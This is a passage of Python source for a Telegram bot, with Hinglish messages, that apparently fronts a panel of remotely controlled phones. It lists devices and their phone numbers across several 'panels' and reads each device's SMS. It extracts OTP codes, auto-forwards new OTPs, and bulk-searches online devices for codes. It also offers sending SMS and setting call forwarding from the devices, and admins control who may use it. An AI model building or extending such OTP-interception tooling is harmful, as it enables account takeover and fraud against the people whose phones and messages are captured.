    nav = []
    if page > 0:
        nav.append(btn("◀️ Prev", f"pg:{page - 1}", icon_slot="prev"))
    nav.append(InlineKeyboardButton(f"📄 {page + 1}/{total_pages}", callback_data="noop"))
    if page < total_pages - 1:
        nav.append(btn("Next ▶️", f"pg:{page + 1}", icon_slot="next"))
    if nav:
        rows.append(nav)
    rows.append([
        btn("↻ REFRESH", "home", icon_slot="refresh"),
        btn("● ONLINE ONLY", "online", icon_slot="online"),
    ])
    rows.append([
        btn("⊞ ALL PANELS", "panels", icon_slot="panel"),
        btn("✕ CLOSE", "close_msg", icon_slot="close"),
    ])
    return InlineKeyboardMarkup(rows)

def online_only_keyboard(devices: list[Device]) -> InlineKeyboardMarkup:
    online = [d for d in devices if d.status == "online"]
    rows = []
    if online:
        for d in online:
            lbl = f"🟢 📱 [{d.db_tag}] {d.numbers[0]}" if d.numbers else f"🟢 ⚙️ [{d.db_tag}] {d.name}"
            rows.append([btn(lbl, f"sel:{d.id}", icon_slot="online")])
    else:
        rows.append([InlineKeyboardButton("😴 Koi device online nahi", callback_data="noop")])
    rows.append([
        btn("↻ REFRESH", "online", icon_slot="refresh"),
        btn("⊟ ALL NUMBERS", "pg:0", icon_slot="list"),
    ])
    rows.append([btn("✕ CLOSE", "close_msg", icon_slot="close")])
    return InlineKeyboardMarkup(rows)

def otp_in_date_range(sms: dict) -> bool:
    today = datetime.now().date()
    yesterday = today - timedelta(days=1)
    tomorrow  = today + timedelta(days=1)
    date_str = sms.get("date") or sms.get("receivedDate") or sms.get("recivedDate") or ""
    if date_str:
        for fmt in ("%d %b %Y %I:%M %p", "%d/%m/%Y", "%Y-%m-%d", "%d-%m-%Y", "%d %b %Y"):
            try:
                parsed = datetime.strptime(date_str.strip()[:20], fmt).date()
                return parsed in (yesterday, today, tomorrow)
            except Exception:
                continue
    ts_raw = sms.get("timestamp")
    if ts_raw:
        try:
            ts = float(ts_raw)
            if ts > 1e11: ts /= 1000
            parsed = datetime.fromtimestamp(ts).date()
            return parsed in (yesterday, today, tomorrow)
        except Exception:
            pass
    return False

def bulksearch_panels_keyboard() -> InlineKeyboardMarkup:
    rows = []
    for tag in sorted(DATABASES.keys()):
        cached = GLOBAL_DEVICE_CACHE.get(tag, [])
        online = sum(1 for d in cached if d.status == "online")
        bar = "🟢" if online > 0 else "🔴"
        safe_tag = tag.replace(" ", "_").replace(":", "").replace("/", "")[:30]
        rows.append([InlineKeyboardButton(
            f"{bar} {tag} — {online} online",
            callback_data=f"bulksearch_panel:{safe_tag}")])
    rows.append([InlineKeyboardButton("✕ CLOSE", callback_data="close_msg")])
    return InlineKeyboardMarkup(rows)

def panels_list_keyboard(is_admin: bool = False, user_id: int = 0, manage_fav: bool = False) -> InlineKeyboardMarkup:
    prefs = get_prefs(user_id)
    favs = [t for t in prefs.get("fav_panels", []) if t in DATABASES]
    rows = []
    visible = [t for t in DATABASES.keys() if is_admin or t not in ADMIN_ONLY_TAGS]

    def _row(tag: str):
        cached = GLOBAL_DEVICE_CACHE.get(tag, [])
        total = len(cached)
        online = sum(1 for d in cached if d.status == "online")
        num_count = sum(len(d.numbers) for d in cached if d.numbers)
        bar = "🟢" if online > 0 else ("🔴" if total > 0 else "⚫")
        safe_tag = tag.replace(" ", "_").replace(":", "").replace("/", "")[:30]
        star = "⭐ " if tag in favs else ""
        lock = "🔒 " if (is_admin and tag in ADMIN_ONLY_TAGS) else ""
        label = f"{star}{lock}{bar} {tag} — {num_count} nums"
        if manage_fav:
            toggle = "⭐" if tag in favs else "☆"
            return [InlineKeyboardButton(f"{toggle} {tag}", callback_data=f"favtoggle:{safe_tag}")]
        return [
            InlineKeyboardButton(label, callback_data=f"panel:{safe_tag}"),
            InlineKeyboardButton("⭐" if tag in favs else "☆", callback_data=f"favtoggle:{safe_tag}"),
        ]

    # Favorites first
    shown = set()
    for tag in favs:
        if tag in visible:
            rows.append(_row(tag))
            shown.add(tag)
    if favs and any(t in visible for t in favs):
        rows.append([InlineKeyboardButton("── all panels ──", callback_data="noop")])
    for tag in sorted(visible):
        if tag in shown:
            continue
        rows.append(_row(tag))
    rows.append([
        InlineKeyboardButton("↻ REFRESH", callback_data="panels"),
        InlineKeyboardButton("⭐ MANAGE FAV", callback_data="fav:manage"),
        InlineKeyboardButton("✕ CLOSE", callback_data="close_msg"),
    ])
    return InlineKeyboardMarkup(rows)

def panel_numbers_text(tag: str, devices: list[Device]) -> str:
    online = sum(1 for d in devices if d.status == "online")
    offline = len(devices) - online
    lines = [
        f"📡 <b>{tag}</b>",
        f"━━━━━━━━━━━━━━━━━━",
        f"🟢 Online: {online}  🔴 Offline: {offline}  📱 Total: {len(devices)}",
        f"━━━━━━━━━━━━━━━━━━",
    ]
    if not devices:
        lines.append("📭 Is panel mein koi device nahi mila.")
    else:
        for i, d in enumerate(devices, 1):
            icon = "🟢" if d.status == "online" else "🔴"
            batt = f"🔋{d.battery}%" if d.battery else ""
            if d.numbers:
                nums_str = " | ".join(d.numbers)
                lines.append(f"{i}. {icon} {nums_str} {batt}")
            else:
                lines.append(f"{i}. {icon} ⚙️ {d.name[:20]} {batt}")
    return "\n".join(lines)

def panel_numbers_keyboard(tag: str, devices: list[Device]) -> InlineKeyboardMarkup:
    rows = []
    for d in devices[:25]:
        icon = "🟢" if d.status == "online" else "🔴"
        if d.numbers:
            lbl = f"{icon} {d.numbers[0]}"
            if len(d.numbers) > 1:
                lbl += f" & {d.numbers[1]}"
        else:
            lbl = f"{icon} ⚙️ {d.name[:20]}"
        rows.append([InlineKeyboardButton(lbl, callback_data=f"sel:{d.id}")])
    rows.append([InlineKeyboardButton("↻ REFRESH", callback_data=f"panelref:{tag.replace(' ', '_').replace(':', '').replace('/', '')[:30]}"),
                 InlineKeyboardButton("← BACK", callback_data="panels")])
    return InlineKeyboardMarkup(rows)

def format_sms_block(sms: dict, num_label: str) -> tuple[str, Optional[str]]:
    body = sms.get("body") or sms.get("message") or sms.get("text") or ""
    otp = extract_otp(body)
    lines = [f"🔑 OTP: <code>{otp}</code>"] if otp else []
    lines.append(f"👤 From: {sms.get('sender','Unknown')}\n📅 Date: {sms_date(sms)}")
    lines.append(f"📱 Number: {num_label}\n\n💬 Message: {body}")
    return "\n".join(lines), otp

def auto_forward_msg(sms: dict, num_label: str) -> str:
    body = sms.get("body") or sms.get("message") or sms.get("text") or ""
    otp = extract_otp(body)
    return (
        f"{pe('otp','✨')} <b>NEW OTP RECEIVED</b> {pe('spark','✨')}\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"│ {pe('otp','🔢')} OTP : <code>{otp}</code>\n"
        f"│ {pe('phone','📱')} Number : {num_label}\n"
        f"│ {pe('user','👤')} From : {sms.get('sender','Unknown')}\n"
        f"│ {pe('clock','📅')} Date : {sms_date(sms)}\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"{pe('msg','💬')} {body}"
    )

def device_action_keyboard(dev_id: str, back_page: int = 0, user_id: int = 0, is_admin: bool = False) -> InlineKeyboardMarkup:
    pinned  = dev_id in user_pinned.get(user_id, set())
    pin_lbl = "📌 UNPIN" if pinned else "📌 PIN"
    rows = [
        [btn("↻ REFRESH OTP", f"sel:{dev_id}", icon_slot="refresh"),
         btn("⊟ LAST 10 SMS", f"msgs:{dev_id}", icon_slot="msg")],
        [btn("📋 COPY NUMBER", f"copynum:{dev_id}", icon_slot="copy"),
         btn(pin_lbl, f"pin:{dev_id}", icon_slot="pin")],
        [btn("◎ DEVICE INFO", f"info:{dev_id}", icon_slot="info"),
         btn("◈ SEND SMS", f"ss:{dev_id}", icon_slot="send")],
        [btn("📞 CALL FORWARD", f"cf:{dev_id}", icon_slot="call")],
    ]
    if is_admin:
        nickname = device_nicknames.get(dev_id, "")
        nick_lbl = f"🏷 [{nickname[:12]}]" if nickname else "🏷 SET NICK"
        rows.append([
            btn(nick_lbl, f"setnick:{dev_id}", icon_slot="gear"),
            btn("⊞ ALL PANELS", "panels", icon_slot="panel"),
        ])
    else:
        rows.append([btn("⊞ ALL PANELS", "panels", icon_slot="panel")])
    rows.append([btn("← BACK", f"pg:{back_page}", icon_slot="back")])
    return InlineKeyboardMarkup(rows)

def admin_panel_text(user_id: int = 0) -> str:
    maint_str = f"{pe('offline','🔴')} MAINTENANCE ON" if MAINTENANCE_MODE else f"{pe('online','🟢')} LIVE"
    role = "SUPER" if is_super(user_id) else ("MOD" if is_mod(user_id) else "USER")
    return (
        f"{pe('admin','🛡')} <b>ADMIN PANEL</b> · {role}\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"{pe('user','👥')} Total Users    : {len(all_users)}\n"
        f"{pe('ok','✅')} Allowed Users  : {len(allowed_users)}\n"
        f"{pe('mod','🛡')} Mods           : {len(MOD_IDS)}\n"
        f"{pe('panel','📡')} Active Chats   : {len(chats_registry)}\n"
        f"{pe('db','🗄')} Connected DBs  : {len(DATABASES)}\n"
        f"{pe('gear','🔧')} Status         : {maint_str}\n"
        f"━━━━━━━━━━━━━━━━━━"
    )

def admin_keyboard(user_id: int = 0) -> InlineKeyboardMarkup:
    """Mods get user tools only. Super gets full config."""
    super_admin = is_super(user_id)
    maint_label = "🟢 MAINT OFF" if MAINTENANCE_MODE else "🔴 MAINT ON"
    keys = [
        [InlineKeyboardButton("━━ 👥 USERS ━━", callback_data="noop")],
        [btn("◈ GRANT ACCESS", "admin_grant_access", icon_slot="grant"),
         btn("◈ REVOKE ACCESS", "admin_revoke_access", icon_slot="revoke")],
        [btn("◎ USER LIST", "admin_users", icon_slot="user"),
         btn("◎ ACCESS LIST", "admin_access_list", icon_slot="list")],
        [btn("🚫 BAN USER", "admin_ban_user", icon_slot="ban"),
         btn("🚫 BAN LIST", "admin_ban_list", icon_slot="ban")],
        [btn("🔁 BULK REVOKE", "admin_bulk_revoke", icon_slot="revoke")],
    ]
    if super_admin:
        keys.extend([
            [btn("◈ BROADCAST", "admin_broadcast", icon_slot="msg")],
            [InlineKeyboardButton("━━ ⚙️ CONFIG ━━", callback_data="noop")],
            [btn("⊕ ADD PANEL URL", "admin_add_main_db", icon_slot="db")],
            [btn("⬡ SET ADMIN PANEL", "admin_setadmin_list", icon_slot="lock")],
            [btn("🛡 MANAGE MODS", "admin_mods", icon_slot="mod")],
            [btn(maint_label, "admin_maintenance", icon_slot="gear"),
             btn("↻ REFRESH", "admin_refresh", icon_slot="refresh")],
            [btn("🖼 WELCOME MEDIA", "wm:menu", icon_slot="spark")],
            [btn("📤 EXPORT DB", "export:menu", icon_slot="db"),
             btn("📥 IMPORT DB", "import:menu", icon_slot="db")],
            [btn("📊 STATS", "admin_stats", icon_slot="list")],
        ])
    else:
        keys.append([btn("↻ REFRESH", "admin_refresh", icon_slot="refresh")])
    keys.append([btn("✕ CLOSE", "close_msg", icon_slot="close")])
    return InlineKeyboardMarkup(keys)

def admin_setadmin_keyboard(chat_id) -> InlineKeyboardMarkup:
    rows = []
    for tag in sorted(DATABASES.keys()):
        safe_tag = tag.replace(" ", "_").replace(":", "").replace("/", "")[:30]
        if tag in ADMIN_ONLY_TAGS:
            label = f"🔒 {tag} (Admin Only)"
        else:
            label = f"🔓 {tag}"
        rows.append([InlineKeyboardButton(label, callback_data=f"toggleadmin:{safe_tag}")])
    rows.append([InlineKeyboardButton("← BACK TO ADMIN", callback_data="admin_refresh"),
                 InlineKeyboardButton("✕ CLOSE",         callback_data="close_msg")])
    return InlineKeyboardMarkup(rows)

def admin_setadmin_text() -> str:
    locked = len(ADMIN_ONLY_TAGS)
    total  = len(DATABASES)
    return (f"🔒 <b>Admin-Only Panels</b>\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"🔒 Hidden: {locked}  |  🔓 Visible: {total - locked}  |  📡 Total: {total}\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"Panel pe click karo → Admin-Only ON/OFF toggle ho jayega:")

async def safe_edit(query, text, reply_markup=None, parse_mode="HTML"):
    try:
        await query.edit_message_text(q(text), reply_markup=reply_markup, parse_mode=parse_mode,
                                      read_timeout=10, write_timeout=10)
    except Exception:
        pass

def find_tag_by_safe(safe_tag: str) -> Optional[str]:
    for tag in DATABASES.keys():
        st = tag.replace(" ", "_").replace(":", "").replace("/", "")[:30]
        if st == safe_tag:
            return tag
    return None

# ═══════════════════════════════════════════════════════
#  TELEGRAM COMMAND HANDLERS
# ═══════════════════════════════════════════════════════

NO_ACCESS_TEXT = (
    f"{pe('ban','🚫')} <b>Access Denied</b>\n"
    f"━━━━━━━━━━━━━━━━━━\n"
    f"Aapko is bot use karne ki ijazat nahi hai.\n"
    f"Admin se contact karein: @admin_username\n"
    f"━━━━━━━━━━━━━━━━━━"
)

async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    user = update.effective_user
    is_admin = is_super(chat_id)
    staff = is_mod(chat_id)

    if all_users.get(chat_id, {}).get("banned"):
        await update.message.reply_text(q("🚫 Aap banned hain."), parse_mode="HTML")
        return

    is_new_user = chat_id not in all_users
    if is_new_user:
        all_users[chat_id] = {
            "name": user.full_name if user else "Unknown",
            "username": user.username or "" if user else "",
            "joined_at": datetime.now().strftime("%d %b %Y %I:%M %p"),
            "banned": False,
        }
        save_data()
        uname_log = f"@{user.username}" if user and user.username else "No username"
        await log_event("JOIN",
            f"👤 Name: {user.full_name if user else 'Unknown'}\n"
            f"🔗 Username: {uname_log}\n"
            f"🆔 ID: <code>{chat_id}</code>"
        )

    chats_registry.add(chat_id)

    if not has_access(chat_id):
        await update.message.reply_text(
            q(
                f"👋 Hello, <b>{user.first_name if user else 'User'}</b>!\n\n"
                f"🚫 <b>Access Required</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"Aapka Account Registered ho gaya.\n"
                f"Bot use karne ke liye admin se access maangein.\n"
                f"Your ID: <code>{chat_id}</code>"
            ),
            parse_mode="HTML"
        )
        for admin_id in ADMIN_IDS:
            try:
                uname = f"@{user.username}" if user and user.username else "No username"
                await ctx.bot.send_message(
                    admin_id,
                    q(
                        f"🔔 <b>New User Request</b>\n"
                        f"Name: {user.full_name if user else 'Unknown'}\n"
                        f"Username: {uname}\n"
                        f"ID: <code>{chat_id}</code>\n\n"
                        f"Access dene ke liye:\n<code>/grant {chat_id}</code>"
                    ),
                    parse_mode="HTML"
                )
            except: pass
        return

    await send_welcome(update, user, is_admin)

# ═══════════════════════════════════════════════════════
#  WELCOME MEDIA — HELPERS & COMMANDS
# ═══════════════════════════════════════════════════════

def _resolve_welcome_media(user_id: int) -> dict:
    """Return per-user media config if set, else global default."""
    per_user = USER_WELCOME_MEDIA.get(user_id)
    if per_user and per_user.get("file_id"):
        return per_user
    return WELCOME_MEDIA

async def _send_welcome_media(send_fn_map: dict, media: dict, name: str, menu, fallback_fn) -> None:
    """
    Dispatch media send.  send_fn_map keys: photo/video/animation/sticker/audio/document.
    fallback_fn: async callable(text, reply_markup, parse_mode).
    """
    caption = media.get("caption", "")
    caption = caption.replace("{name}", name)
    wrapped = q(caption)
    mtype   = media.get("type")
    file_id = media.get("file_id")
    enabled = media.get("enabled", True)

    if enabled and mtype and file_id:
        try:
            send_kwargs = dict(caption=wrapped, reply_markup=menu, parse_mode="HTML")
            if mtype == "sticker":
                await send_fn_map["sticker"](file_id)
                await fallback_fn(wrapped, menu, "HTML")
            elif mtype in send_fn_map:
                await send_fn_map[mtype](file_id, **send_kwargs)
            else:
                await fallback_fn(wrapped, menu, "HTML")
            return
        except Exception:
            pass
    await fallback_fn(wrapped, menu, "HTML")


async def send_welcome(update: Update, user, is_admin: bool) -> None:
    """Send welcome message — per-user override first, then global default."""
    uid    = user.id if user else 0
    name   = user.first_name if user else "User"
    menu   = get_reply_menu(uid, is_admin=is_admin or is_mod(uid))
    media  = _resolve_welcome_media(uid)

    msg = update.message
    send_fn_map = {
        "photo":     lambda fid, **kw: msg.reply_photo(fid, **kw),
        "video":     lambda fid, **kw: msg.reply_video(fid, **kw),
        "animation": lambda fid, **kw: msg.reply_animation(fid, **kw),
        "sticker":   lambda fid: msg.reply_sticker(fid),
        "audio":     lambda fid, **kw: msg.reply_audio(fid, **kw),
        "document":  lambda fid, **kw: msg.reply_document(fid, **kw),
    }
    async def fallback(text, rm, pm):
        await msg.reply_text(text, reply_markup=rm, parse_mode=pm)

    await _send_welcome_media(send_fn_map, media, name, menu, fallback)


async def send_welcome_to(chat_id: int, user, is_admin: bool, bot, force_media: Optional[dict] = None) -> None:
    """Bot-initiated welcome (for preview / grant notification).
    force_media: if supplied, overrides lookup (used for per-user preview)."""
    uid    = getattr(user, "id", chat_id)
    name   = getattr(user, "first_name", "User")
    menu   = get_reply_menu(uid, is_admin=is_admin or is_mod(uid))
    media  = force_media if force_media is not None else _resolve_welcome_media(uid)

    send_fn_map = {
        "photo":     lambda fid, **kw: bot.send_photo(chat_id, fid, **kw),
        "video":     lambda fid, **kw: bot.send_video(chat_id, fid, **kw),
        "animation": lambda fid, **kw: bot.send_animation(chat_id, fid, **kw),
        "sticker":   lambda fid: bot.send_sticker(chat_id, fid),
        "audio":     lambda fid, **kw: bot.send_audio(chat_id, fid, **kw),
        "document":  lambda fid, **kw: bot.send_document(chat_id, fid, **kw),
    }
    async def fallback(text, rm, pm):
        await bot.send_message(chat_id, text, reply_markup=rm, parse_mode=pm)

    await _send_welcome_media(send_fn_map, media, name, menu, fallback)


def _welcome_manage_kb() -> InlineKeyboardMarkup:
    enabled   = WELCOME_MEDIA.get("enabled", True)
    has_media = bool(WELCOME_MEDIA.get("file_id"))
    toggle_lbl = "🔴 DISABLE MEDIA" if enabled else "🟢 ENABLE MEDIA"
    row0 = [InlineKeyboardButton("🖼 SET MEDIA",    callback_data="wm:set_media"),
            InlineKeyboardButton("✏️ EDIT CAPTION",  callback_data="wm:edit_caption")]
    if has_media:
        row0.append(InlineKeyboardButton("❌ CLEAR", callback_data="wm:clear_media"))
    rows = [
        row0,
        [InlineKeyboardButton(toggle_lbl,           callback_data="wm:toggle")],
        [InlineKeyboardButton("👁 PREVIEW",         callback_data="wm:preview"),
         InlineKeyboardButton("🗑 RESET ALL",       callback_data="wm:reset")],
        [InlineKeyboardButton("👤 USER OVERRIDES",  callback_data="wm:user_list")],
        [InlineKeyboardButton("✕ CLOSE",           callback_data="close_msg")],
    ]
    return InlineKeyboardMarkup(rows)


def _user_override_list_kb() -> InlineKeyboardMarkup:
    rows = []
    for uid, media in USER_WELCOME_MEDIA.items():
        udata  = all_users.get(uid, {})
        name   = udata.get("name", f"User {uid}")
        mtype  = media.get("type") or "text"
        icon   = {"photo": "🖼", "video": "🎬", "animation": "🎞",
                  "sticker": "🎨", "audio": "🎵", "document": "📄"}.get(mtype, "💬")
        rows.append([
            InlineKeyboardButton(f"{icon} {name} ({uid})",
                                 callback_data=f"wm:user_view:{uid}"),
        ])
    rows.append([InlineKeyboardButton("➕ ADD OVERRIDE", callback_data="wm:user_add"),
                 InlineKeyboardButton("← BACK",          callback_data="wm:menu")])
    return InlineKeyboardMarkup(rows)


def _user_override_view_kb(uid: int) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🖼 SET MEDIA",    callback_data=f"wm:user_set_media:{uid}"),
         InlineKeyboardButton("✏️ EDIT CAPTION", callback_data=f"wm:user_edit_caption:{uid}")],
        [InlineKeyboardButton("👁 PREVIEW",      callback_data=f"wm:user_preview:{uid}"),
         InlineKeyboardButton("🗑 DELETE",       callback_data=f"wm:user_delete:{uid}")],
        [InlineKeyboardButton("← BACK",         callback_data="wm:user_list")],
    ])


def _welcome_status_text() -> str:
    mtype   = WELCOME_MEDIA.get("type") or "None (text only)"
    enabled = WELCOME_MEDIA.get("enabled", True)
    has_m   = bool(WELCOME_MEDIA.get("file_id"))
    caption = WELCOME_MEDIA.get("caption", "")
    override_count = len(USER_WELCOME_MEDIA)
    return (
        f"🖼 <b>WELCOME MEDIA MANAGER</b>\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"📎 Default type   : <b>{mtype}</b>\n"
        f"{'✅' if has_m else '❌'} Default media : <b>{'Set' if has_m else 'Not set'}</b>\n"
        f"{'🟢' if enabled else '🔴'} Status        : <b>{'Enabled' if enabled else 'Disabled'}</b>\n"
        f"👤 User overrides : <b>{override_count}</b>\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"📝 <b>Default caption:</b>\n"
        f"<i>{caption[:250]}{'...' if len(caption) > 250 else ''}</i>\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"<i>{{name}} → replaced with user's first name</i>"
    )


async def cmd_setwelcome(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    """Admin command: open welcome manager. Optional arg: user_id for per-user override."""
    chat_id = update.effective_chat.id
    if chat_id not in ADMIN_IDS:
        await update.message.reply_text(q("🚫 Admin only."), parse_mode="HTML")
        return

    # /setwelcome <user_id>  →  jump straight to per-user media capture
    if ctx.args:
        try:
            target_uid = int(ctx.args[0])
        except ValueError:
            await update.message.reply_text(q("❌ Valid user ID daalein."), parse_mode="HTML")
            return
        pending_setwelcome[chat_id] = target_uid
        udata = all_users.get(target_uid, {})
        name  = udata.get("name", f"User {target_uid}")
        await update.message.reply_text(
            q(
                f"👤 <b>Per-User Media — {name} ({target_uid})</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"Ab koi media bhejein (photo / video / GIF / sticker / audio / doc).\n"
                f"Yeh user ko /start karne par yahi welcome dikhega.\n"
                f"<i>/cancel to cancel.</i>"
            ),
            parse_mode="HTML"
        )
        return

    # No arg → global manager
    await update.message.reply_text(
        q(_welcome_status_text()),
        reply_markup=_welcome_manage_kb(),
        parse_mode="HTML"
    )


async def cmd_welcome(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    """Alias for /setwelcome."""
    await cmd_setwelcome(update, ctx)


async def cmd_grant(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    if chat_id not in ADMIN_IDS: return
    if not ctx.args:
        await update.message.reply_text(q("Usage: <code>/grant &lt;user_id&gt;</code>"), parse_mode="HTML")
        return
    try:
        target_id = int(ctx.args[0])
        grant_access(target_id)
        udata = all_users.get(target_id, {})
        name = udata.get("name", "Unknown")
        await update.message.reply_text(q(f"✅ Access granted to {name} ({target_id})"), parse_mode="HTML")
        await log_event("GRANT",
            f"🆔 User: <code>{target_id}</code>\n"
            f"👤 Name: {name}\n"
            f"🛡 By admin: <code>{chat_id}</code>"
        )
        try:
            await ctx.bot.send_message(
                target_id,
                q("✅ <b>Access Granted!</b>\n\nAapko bot use karne ki ijazat mil gayi.\n/start likhein."),
                parse_mode="HTML"
            )
        except: pass
    except (ValueError, IndexError):
        await update.message.reply_text(q("❌ Invalid user ID."), parse_mode="HTML")

async def cmd_revoke(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    if chat_id not in ADMIN_IDS: return
    if not ctx.args:
        await update.message.reply_text(q("Usage: <code>/revoke &lt;user_id&gt;</code>"), parse_mode="HTML")
        return
    try:
        target_id = int(ctx.args[0])
        revoke_access(target_id)
        await update.message.reply_text(q(f"❌ Access revoked for user {target_id}"), parse_mode="HTML")
        await log_event("REVOKE",
            f"🆔 User: <code>{target_id}</code>\n"
            f"🛡 By admin: <code>{chat_id}</code>"
        )
    except (ValueError, IndexError):
        await update.message.reply_text(q("❌ Invalid user ID."), parse_mode="HTML")

async def cmd_setadminpanel(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    if chat_id not in ADMIN_IDS: return
    if not ctx.args:
        lines = ["🔒 <b>Admin-Only Panel Set karo</b>", "━━━━━━━━━━━━━━━━━━",
                 "Usage: <code>/setadminpanel TAG_NAME</code>", "",
                 "<b>Available Panels:</b>"]
        for tag in sorted(DATABASES.keys()):
            lock = "🔒 " if tag in ADMIN_ONLY_TAGS else "   "
            lines.append(f"{lock}<code>{tag}</code>")
        await update.message.reply_text("\n".join(lines), parse_mode="HTML")
        return
    tag = ctx.args[0].strip()
    if tag not in DATABASES:
        await update.message.reply_text(f"❌ Panel '{tag}' nahi mila. Sahi TAG naam likho.")
        return
    ADMIN_ONLY_TAGS.add(tag)
    save_data()
    await update.message.reply_text(
        f"🔒 Panel <code>{tag}</code> ab <b>Admin-Only</b> ho gaya!\n"
        f"Users ko ab ye panel nahi dikhega.",
        parse_mode="HTML"
    )

async def cmd_unsetadminpanel(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    if chat_id not in ADMIN_IDS: return
    if not ctx.args:
        if not ADMIN_ONLY_TAGS:
            await update.message.reply_text("ℹ️ Abhi koi admin-only panel set nahi hai.")
            return
        lines = ["🔓 <b>Admin-Only Panels (unlock karo):</b>", "━━━━━━━━━━━━━━━━━━",
                 "Usage: <code>/unsetadminpanel TAG_NAME</code>", ""]
        for tag in sorted(ADMIN_ONLY_TAGS):
            lines.append(f"🔒 <code>{tag}</code>")
        await update.message.reply_text("\n".join(lines), parse_mode="HTML")
        return
    tag = ctx.args[0].strip()
    if tag not in ADMIN_ONLY_TAGS:
        await update.message.reply_text(f"ℹ️ Panel '{tag}' admin-only nahi tha.")
        return
    ADMIN_ONLY_TAGS.discard(tag)
    save_data()
    await update.message.reply_text(
        f"🔓 Panel <code>{tag}</code> ab <b>sab ko visible</b> ho gaya!",
        parse_mode="HTML"
    )

async def cmd_adminpanels(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    if chat_id not in ADMIN_IDS: return
    if not ADMIN_ONLY_TAGS:
        await update.message.reply_text("ℹ️ Koi panel admin-only set nahi hai abhi.")
        return
    lines = [f"🔒 <b>Admin-Only Panels ({len(ADMIN_ONLY_TAGS)} total):</b>", "━━━━━━━━━━━━━━━━━━"]
    for tag in sorted(ADMIN_ONLY_TAGS):
        lines.append(f"🔒 <code>{tag}</code>")
    lines += ["━━━━━━━━━━━━━━━━━━", "Unhide: <code>/unsetadminpanel TAG</code>"]
    await update.message.reply_text("\n".join(lines), parse_mode="HTML")

async def on_callback(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    query = update.callback_query
    data = query.data or ""
    chat_id = query.message.chat_id
    is_admin = is_super(chat_id)          # full admin
    staff = is_mod(chat_id)               # super or mod
    compact = get_prefs(chat_id).get("compact", False)

    if all_users.get(chat_id, {}).get("banned") or is_spamming(chat_id):
        await query.answer(); return

    # ── MAINTENANCE GATE ────────────────────────────────
    if is_under_maintenance(chat_id):
        await query.answer(f"🔧 {MAINTENANCE_MSG[:180]}", show_alert=True)
        return

    if data == "noop": await query.answer(); return
    if data == "close_msg":
        await query.answer()
        try: await query.message.delete()
        except: pass
        return

    if not has_access(chat_id):
        await query.answer("🚫 Access nahi hai!", show_alert=True)
        return

    await query.answer()

    if data in ("home",) or data.startswith("backpg:") or data.startswith("pg:"):
        user_focus.pop(chat_id, None)
        pg = 0
        if data.startswith("backpg:") or data.startswith("pg:"):
            try: pg = int(data.split(":")[1])
            except: pg = 0
        user_page[chat_id] = pg
        devices = await get_all_devices(is_admin)
        await safe_edit(
            query,
            device_list_header(devices, pg, compact=compact),
            reply_markup=device_list_keyboard(devices, pg, compact=compact),
        )
        return

    if data == "panels":
        user_focus.pop(chat_id, None)
        visible_tags = [t for t in DATABASES if is_admin or t not in ADMIN_ONLY_TAGS]
        total_panels = len(visible_tags)
        total_devs = sum(len(GLOBAL_DEVICE_CACHE.get(t, [])) for t in visible_tags)
        grand_online = sum(
            sum(1 for d in GLOBAL_DEVICE_CACHE.get(t, []) if d.status == "online")
            for t in visible_tags
        )
        header = (f"🗂 <b>ALL PANELS</b>\n"
                  f"━━━━━━━━━━━━━━━━━━\n"
                  f"📡 Panels: {total_panels}  |  📱 Devices: {total_devs}\n"
                  f"🟢 Online: {grand_online}  🔴 Offline: {total_devs - grand_online}\n"
                  f"⭐ = favorite · star pe tap → pin/unpin\n"
                  f"━━━━━━━━━━━━━━━━━━\n"
                  f"Panel pe click karo → numbers:")
        await safe_edit(
            query, header,
            reply_markup=panels_list_keyboard(is_admin=is_admin, user_id=chat_id),
        )
        return

    if data == "online":
        devices = await get_all_devices(is_admin)
        await safe_edit(query, "🟢 ONLINE NUMBERS", reply_markup=online_only_keyboard(devices))
        return

    if data.startswith("panel:"):
        safe_tag = data[6:]
        original_tag = find_tag_by_safe(safe_tag)
        if not original_tag:
            await safe_edit(query, "❌ Panel nahi mila.")
            return
        if original_tag in ADMIN_ONLY_TAGS and not is_admin:
            await query.answer("🚫 Aapke paas is panel ka access nahi hai!", show_alert=True)
            return
        devices = await get_panel_devices(original_tag)
        text = panel_numbers_text(original_tag, devices)
        await safe_edit(query, text, reply_markup=panel_numbers_keyboard(original_tag, devices))
        return

    if data.startswith("bulksearch_panel:") and is_admin:
        safe_tag = data[17:]
        original_tag = find_tag_by_safe(safe_tag)
        if not original_tag:
            await safe_edit(query, "❌ Panel nahi mila.")
            return
        devices = await get_panel_devices(original_tag, is_admin=True)
        online_devices = [d for d in devices if d.status == "online" and d.numbers]
        if not online_devices:
            await safe_edit(
                query,
                f"📡 <b>{original_tag}</b>\n\n😴 Is panel mein koi online device nahi hai.",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("← BACK", callback_data="bulksearch_back")]])
            )
            return

        try:
            await query.edit_message_text(
                f"⏳ <b>{original_tag}</b> panel check ho raha hai...\n"
                f"🟢 {len(online_devices)} online devices ke SMS check ho rahe hain...",
                parse_mode="HTML"
            )
        except Exception: pass

        sms_tasks = await asyncio.gather(*(get_device_sms(d, limit=20) for d in online_devices))
        today = datetime.now().date()
        yesterday = today - timedelta(days=1)
